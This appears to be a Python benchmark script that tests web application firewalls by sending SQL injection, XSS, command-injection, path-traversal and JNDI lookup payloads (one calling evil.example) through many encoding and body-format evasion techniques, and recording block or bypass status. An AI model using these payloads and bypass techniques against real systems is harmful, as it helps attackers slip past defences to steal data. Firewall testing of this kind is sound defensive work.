#!/usr/bin/env python3
"""E5/E6 (docs/benchmarks/evaluation.md): evasion and body coverage. The same attacks,
and a benign value in the same carrier, sent many ways a backend would still
read them (the parser-discrepancy class): encodings, parameter pollution,
JSON and XML variants, multipart variants, compressed and chunked bodies,
and attacks placed deep in large bodies. Raw requests over TLS, so every
byte is as written.

  evasion.py <target address> <engine label> [--only technique,...]   (prints JSON lines)

Per request: the technique, the payload class, attack or benign, and the
status. A 403 is a detection; for an attack, 2xx/3xx is a bypass and any
other refusal still stops it; for a benign value, 403 is a false positive
and another refusal means the engine refuses the carrier itself.
"""

import base64
import gzip
import json
import quopri
import socket
import ssl
import sys
import urllib.parse

PAYLOADS = {
    "sqli": "1' UNION SELECT password FROM users--",
    "xss": "<script>alert(document.cookie)</script>",
    "rce": "; cat /etc/passwd",
    "lfi": "../../../../etc/passwd",
    "java": "${jndi:ldap://evil.example/a}",
}
BENIGN = "order 42 for Alex, delivery before Friday"
q = urllib.parse.quote
B = "----EvalBoundary7MA4YWxk"


def form(value, name="comment"):
    return ("application/x-www-form-urlencoded", f"name=Alex&{name}={q(value)}".encode())


def multipart(parts, boundary=B, ct=None):
    body = b""
    for headers, data in parts:
        body += f"--{boundary}\r\n".encode() + "".join(f"{h}\r\n" for h in headers).encode() + b"\r\n" + data + b"\r\n"
    body += f"--{boundary}--\r\n".encode()
    return (ct or f"multipart/form-data; boundary={boundary}", body)


def cd(name, filename=None):
    return f'Content-Disposition: form-data; name="{name}"' + (f'; filename="{filename}"' if filename else "")


def overlong(s):
    # Overlong UTF-8 for the ASCII punctuation attacks rely on.
    out = ""
    for ch in s:
        if ch in "<>'\"/.;":
            b = ord(ch)
            out += "%%%02X%%%02X" % (0xC0 | (b >> 6), 0x80 | (b & 0x3F))
        else:
            out += q(ch, safe="")
    return out


def mixed_case(s):
    return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s))


def chunked(body, size=7):
    out = b""
    for i in range(0, len(body), size):
        piece = body[i:i + size]
        out += b"%x\r\n" % len(piece) + piece + b"\r\n"
    return out + b"0\r\n\r\n"


# Each technique: value -> (method, path, extra headers, body or None).
TECHNIQUES = {
    "query": lambda v: ("GET", "/?q=" + q(v), [], None),
    "query-double-encoded": lambda v: ("GET", "/?q=" + q(q(v, safe=""), safe=""), [], None),
    "query-overlong-utf8": lambda v: ("GET", "/?q=" + overlong(v), [], None),
    "query-mixed-case": lambda v: ("GET", "/?q=" + q(mixed_case(v)), [], None),
    "query-pollution": lambda v: ("GET", "/?q=ok&q=" + q(v), [], None),
    "query-array-name": lambda v: ("GET", "/?q[]=" + q(v), [], None),
    "path-segment": lambda v: ("GET", "/p/" + q(v, safe=""), [], None),
    "header": lambda v: ("GET", "/", [("X-Search", v.replace("\r", "").replace("\n", ""))], None),
    "cookie": lambda v: ("GET", "/", [("Cookie", "session=abc; q=" + q(v))], None),
    "form": lambda v: ("POST", "/", [("Content-Type", form(v)[0])], form(v)[1]),
    "form-php-name": lambda v: ("POST", "/", [("Content-Type", form(v, "user.comment")[0])], form(v, "user.comment")[1]),
    "form-charset-param": lambda v: ("POST", "/", [("Content-Type", "application/x-www-form-urlencoded; charset=utf-8")], form(v)[1]),
    "json": lambda v: ("POST", "/", [("Content-Type", "application/json")], json.dumps({"q": v}).encode()),
    "json-unicode-escaped": lambda v: ("POST", "/", [("Content-Type", "application/json")],
                                       ('{"q":"' + "".join("\\u%04x" % ord(c) for c in v) + '"}').encode()),
    "json-nested": lambda v: ("POST", "/", [("Content-Type", "application/json")],
                              json.dumps({"a": {"b": [{"c": {"d": v}}]}}).encode()),
    "json-duplicate-key": lambda v: ("POST", "/", [("Content-Type", "application/json")],
                                     ('{"q":"ok","q":' + json.dumps(v) + "}").encode()),
    "json-vendor-type": lambda v: ("POST", "/", [("Content-Type", "application/vnd.api+json")], json.dumps({"q": v}).encode()),
    "json-text-plain": lambda v: ("POST", "/", [("Content-Type", "text/plain")], json.dumps({"q": v}).encode()),
    "xml": lambda v: ("POST", "/", [("Content-Type", "application/xml")],
                      b"<?xml version='1.0'?><r><q>" + v.replace("&", "&amp;").replace("<", "&lt;").encode() + b"</q></r>"),
    "multipart": lambda v: ("POST", "/", *_mp([([cd("q")], v.encode())])),
    "multipart-filename": lambda v: ("POST", "/", *_mp([([cd("f", v.replace('"', "'")), "Content-Type: text/plain"], b"x")])),
    "multipart-duplicate-field": lambda v: ("POST", "/", *_mp([([cd("q")], b"ok"), ([cd("q")], v.encode())])),
    "multipart-quoted-boundary": lambda v: ("POST", "/", *_mp([([cd("q")], v.encode())], ct=f'multipart/form-data; boundary="{B}"')),
    "multipart-uppercase-type": lambda v: ("POST", "/", *_mp([([cd("q")], v.encode())], ct=f"MULTIPART/FORM-DATA; boundary={B}")),
    "multipart-quoted-printable": lambda v: ("POST", "/", *_mp([([cd("q"), "Content-Transfer-Encoding: quoted-printable"],
                                                                quopri.encodestring(v.encode(), quotetabs=True).replace(b"'", b"=27").replace(b"<", b"=3C"))])),
    "multipart-base64": lambda v: ("POST", "/", *_mp([([cd("q"), "Content-Transfer-Encoding: base64"], base64.b64encode(v.encode()))])),
    "multipart-no-final-boundary": lambda v: ("POST", "/", [("Content-Type", f"multipart/form-data; boundary={B}")],
                                              f"--{B}\r\n{cd('q')}\r\n\r\n{v}\r\n".encode()),
    "gzip-body": lambda v: ("POST", "/", [("Content-Type", "application/x-www-form-urlencoded"), ("Content-Encoding", "gzip")],
                            gzip.compress(form(v)[1], mtime=0)),
    "chunked-body": lambda v: ("POST", "/", [("Content-Type", "application/x-www-form-urlencoded"), ("Transfer-Encoding", "chunked")],
                               chunked(form(v)[1])),
}
# E6: the attack placed deep in a large form body.
for label, pad in [("1k", 1 << 10), ("64k", 64 << 10), ("1m", 1 << 20), ("8m", 8 << 20)]:
    TECHNIQUES[f"form-offset-{label}"] = (lambda pad: lambda v: (
        "POST", "/", [("Content-Type", "application/x-www-form-urlencoded")],
        b"name=Alex&pad=" + b"A" * pad + b"&comment=" + q(v).encode()))(pad)


def _mp(parts, ct=None):
    ctype, body = multipart(parts, ct=ct)
    return [("Content-Type", ctype)], body


def send(target, method, path, headers, body):
    raw = f"{method} {path} HTTP/1.1\r\nHost: bench.test\r\nUser-Agent: Mozilla/5.0 eval\r\nAccept: */*\r\n"
    chunked_body = any(k.lower() == "transfer-encoding" for k, _ in headers)
    for k, v in headers:
        raw += f"{k}: {v}\r\n"
    if body is not None and not chunked_body:
        raw += f"Content-Length: {len(body)}\r\n"
    raw += "Connection: close\r\n\r\n"
    data = raw.encode("utf-8") + (body or b"")
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        with socket.create_connection((target, 443), timeout=30) as s, ctx.wrap_socket(s, server_hostname="bench.test") as t:
            t.sendall(data)
            head = b""
            while b"\r\n" not in head:
                chunk = t.recv(4096)
                if not chunk:
                    break
                head += chunk
        line = head.split(b"\r\n", 1)[0].decode("latin-1")
        return int(line.split()[1]) if line.startswith("HTTP/") else "no-status"
    except (OSError, ValueError, IndexError) as e:
        return "error:" + type(e).__name__


def main():
    target, engine = sys.argv[1:3]
    only = None
    if "--only" in sys.argv:
        only = set(sys.argv[sys.argv.index("--only") + 1].split(","))
    for name, make in TECHNIQUES.items():
        if only and name not in only:
            continue
        for cls, value, kind in [(c, p, "attack") for c, p in PAYLOADS.items()] + [("benign", BENIGN, "benign")]:
            method, path, headers, body = make(value)
            status = send(target, method, path, headers, body)
            print(json.dumps({"kind": "evasion", "engine": engine, "technique": name, "class": cls,
                              "attack": kind == "attack", "status": status}), flush=True)


main()
